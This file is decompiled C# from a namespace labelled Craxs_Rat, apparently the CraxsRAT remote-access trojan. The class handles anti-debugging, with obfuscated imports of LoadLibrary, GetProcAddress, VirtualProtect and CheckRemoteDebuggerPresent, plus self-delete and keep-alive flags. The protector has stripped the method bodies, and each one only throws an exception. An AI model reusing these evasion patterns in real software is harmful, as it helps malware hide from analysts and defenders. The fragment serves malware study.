using System;
using System.Diagnostics;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

namespace Craxs_Rat.Craxs_Rat.Security;

public class DebuggerPrograms
{
	[CompilerGenerated]
	private sealed class VB_0024StateMachine_13_Start : IAsyncStateMachine
	{
		public int _0024State;

		public AsyncVoidMethodBuilder _0024Builder;

		internal Process _0024VB_0024Local_CurrentProcess;

		internal bool _0024VB_0024ResumableLocal_checkDebuggerPresentResult_00240;

		internal string _0024VB_0024ResumableLocal_location_00241;

		internal ProcessStartInfo _0024VB_0024ResumableLocal_psi_00242;

		internal TaskAwaiter _0024A0;

		[MethodImpl(MethodImplOptions.NoInlining)]
		public VB_0024StateMachine_13_Start()
		{
			throw new Exception("禁");
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		[CompilerGenerated]
		internal void MoveNext()
		{
			throw new Exception("禁");
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerNonUserCode]
		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
		}

		static VB_0024StateMachine_13_Start()
		{
			NETShieldRT.Execute();
		}
	}

	private static bool isDebuggerPresent;

	private static Process currentProcess;

	public static bool SelfDelete;

	public static string AlertMessage;

	public static bool KeepAlive;

	public static bool ShowAlert;

	[MethodImpl(MethodImplOptions.NoInlining)]
	static DebuggerPrograms()
	{
		/*calli with instance method signature not supportd*/;
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	public DebuggerPrograms()
	{
		throw new Exception("禁");
	}

	[DllImport("kernel32.dll", EntryPoint = "LoadLibrary")]
	internal static extern IntPtr VM34523865(string a);

	[DllImport("kernel32.dll", EntryPoint = "GetProcAddress")]
	internal static extern IntPtr VM89283879(IntPtr a, string b);

	[DllImport("kernel32.dll", EntryPoint = "VirtualProtect")]
	internal static extern IntPtr VM607063457(IntPtr a, int b, uint c, ref uint d);

	[DllImport("kernel32.dll", ExactSpelling = true, SetLastError = true)]
	private static extern bool CheckRemoteDebuggerPresent(IntPtr hProcess, ref bool isDebuggerPresent);

	[MethodImpl(MethodImplOptions.NoInlining)]
	private static bool VM1094388875()
	{
		throw new Exception("禁");
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	[AsyncStateMachine(typeof(VB_0024StateMachine_13_Start))]
	[DebuggerStepThrough]
	public static void Start(Process CurrentProcess)
	{
		throw new Exception("禁");
	}
}
